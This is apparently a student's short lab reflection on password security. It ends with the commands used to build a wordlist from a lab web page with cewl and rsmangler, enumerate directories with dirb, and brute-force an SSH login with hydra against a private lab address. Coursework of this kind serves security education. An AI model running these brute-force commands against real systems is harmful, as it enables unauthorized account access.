Reflection:

All my passwords are about 18 characters with various characters, so I'd wager that they're not that guessable. However, a few of them are repeated over a few different systems. I haven't found them on any password detector like haveibeenpwned or rockyou. I can improve my password tradecraft by having more passwords for each system. I think something that i'm doing right is that my passwords are very complex.

This lab got a little tedious as some of the passwords didn't get added to the mangled list. 

The goal of this lab, was to brute force guess passwords with hydra. We explored the two different ways in which we can do so.

Commands used: (only listed one of each) 

cewl http://10.0.5.21/bios/frodo -d 1 | grep '[A-Z]' > frodo.small.txt

rsmangler --file frodo.small.txt -x 12 -m 9  -l -s -e -i -p -u  -a --output frodo.mangled.txt

dirb http://10.0.5.21 -r

sudo hydra -l frodo.baggins -P frodo.mangled.txt 10.0.5.21 ssh 





